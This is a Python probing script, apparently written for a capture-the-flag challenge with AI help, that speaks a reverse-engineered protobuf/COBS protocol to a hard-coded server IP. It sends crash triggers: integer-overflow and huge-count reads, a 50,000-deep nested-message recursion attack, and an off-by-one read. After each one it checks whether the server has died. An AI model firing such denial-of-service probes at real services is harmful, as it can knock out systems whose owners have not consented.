#!/usr/bin/env python3
"""
mystery server II - probing script.

Tries several candidate crash/bug triggers against the server and reports
back everything it receives, including from a follow-up connection made
right after, in case a crash/recovery window leaks something.

Protocol recap (reverse-engineered from the `client` binary):

    ClientToServer.msg (oneof):
      1: string  echo_request
      2: StoreMessage store_data   { 1: string msg; 2: StoreMessage next; }
      3: uint32  read_msg_index
      4: ReadFlag read_flag        (empty)
      5: ReadMultipleMessages read_multiple { 1: uint32 start; 2: uint32 count; }

Framed as: protobuf bytes -> COBS-encode -> append single 0x00 delimiter.

Comments and breakdown written by claude
"""

import socket
import time

HOST = "34.40.133.67"
PORT = 6767


def cobs_encode(data: bytes) -> bytes:
    out = bytearray()
    idx = 0
    while True:
        zpos = data.find(b"\x00", idx)
        if zpos == -1:
            seg = data[idx:]
            out.append(len(seg) + 1)
            out.extend(seg)
            break
        else:
            seg = data[idx:zpos]
            out.append(len(seg) + 1)
            out.extend(seg)
            idx = zpos + 1
    return bytes(out)


def cobs_decode(data: bytes) -> bytes:
    out = bytearray()
    idx = 0
    while idx < len(data):
        code = data[idx]
        idx += 1
        run = data[idx:idx + code - 1]
        out.extend(run)
        idx += code - 1
        if code < 0xFF and idx < len(data):
            out.append(0)
    return bytes(out)


def varint(n: int) -> bytes:
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def tag(field_no: int, wire_type: int) -> bytes:
    return varint((field_no << 3) | wire_type)


def frame(protobuf_bytes: bytes) -> bytes:
    return cobs_encode(protobuf_bytes) + b"\x00"


def msg_read_index(index: int) -> bytes:
    return frame(tag(3, 0) + varint(index))


def msg_read_multiple(start: int, count: int) -> bytes:
    inner = tag(1, 0) + varint(start) + tag(2, 0) + varint(count)
    return frame(tag(5, 2) + varint(len(inner)) + inner)


def msg_echo(s: str) -> bytes:
    b = s.encode()
    return frame(tag(1, 2) + varint(len(b)) + b)


def msg_store(s: str, next_bytes: bytes = None) -> bytes:
    b = s.encode()
    inner = tag(1, 2) + varint(len(b)) + b
    if next_bytes is not None:
        inner += tag(2, 2) + varint(len(next_bytes)) + next_bytes
    return frame(tag(2, 2) + varint(len(inner)) + inner)


def build_nested_store(depth: int, leaf_msg: str = "x") -> bytes:
    """Build a StoreMessage protobuf (not yet outer-framed/tagged) nested `depth` deep."""
    b = leaf_msg.encode()
    node = tag(1, 2) + varint(len(b)) + b  # innermost: just msg, no next
    for _ in range(depth):
        empty = b""
        cur = tag(1, 2) + varint(len(empty)) + empty + tag(2, 2) + varint(len(node)) + node
        node = cur
    return node


def send_and_recv(payload: bytes, label: str, timeout=5):
    print(f"\n=== {label} ===")
    print("payload:", payload.hex() if len(payload) < 200 else f"<{len(payload)} bytes>")
    try:
        with socket.create_connection((HOST, PORT), timeout=timeout) as s:
            s.sendall(payload)
            s.settimeout(timeout)
            data = b""
            try:
                while True:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                    if b"\x00" in chunk:
                        break
            except socket.timeout:
                pass
            print("response bytes:", data.hex() if len(data) < 2000 else f"<{len(data)} bytes>")
            if data:
                parts = data.split(b"\x00", 1)
                try:
                    pb = cobs_decode(parts[0])
                    print("decoded protobuf:", pb)
                    try:
                        print("as text:", pb.decode(errors="replace"))
                    except Exception:
                        pass
                except Exception as e:
                    print("cobs decode failed:", e)
            return data
    except (ConnectionResetError, BrokenPipeError, OSError) as e:
        print("connection error:", e)
        return None


def check_alive():
    print("\n--- liveness check (echo) ---")
    resp = send_and_recv(msg_echo("ping"), "liveness echo", timeout=5)
    return resp is not None and len(resp) > 0


if __name__ == "__main__":
    print("[*] Baseline liveness check")
    check_alive()

    # Candidate 1: read an index that was (almost certainly) never stored
    send_and_recv(msg_read_index(0xFFFFFFFF), "read_index huge (0xFFFFFFFF)")
    time.sleep(1)
    check_alive()

    # Candidate 2: read_multiple with start+count overflowing u32
    send_and_recv(msg_read_multiple(0xFFFFFFFF, 0xFFFFFFFF), "read_multiple overflow (start+count > u32::MAX)")
    time.sleep(1)
    check_alive()

    # Candidate 3: read_multiple with huge count alone (potential huge allocation / OOM / long loop)
    send_and_recv(msg_read_multiple(0, 0xFFFFFFFF), "read_multiple huge count, start=0")
    time.sleep(1)
    check_alive()

    # Candidate 4: deeply nested StoreMessage (recursion depth attack)
    for depth in (1000, 10000, 50000):
        nested = build_nested_store(depth)
        payload = frame(tag(2, 2) + varint(len(nested)) + nested)
        send_and_recv(payload, f"deeply nested store, depth={depth}")
        time.sleep(1)
        alive = check_alive()
        if not alive:
            print(f"[!] Server appears to have died after depth={depth}. Stopping nesting escalation.")
            break

    # Candidate 5: read_index just past a freshly stored single message (off-by-one)
    send_and_recv(msg_store("probe"), "store 'probe'")
    send_and_recv(msg_read_index(1), "read_index 1 (immediately after storing index 0)")
    time.sleep(1)
    check_alive()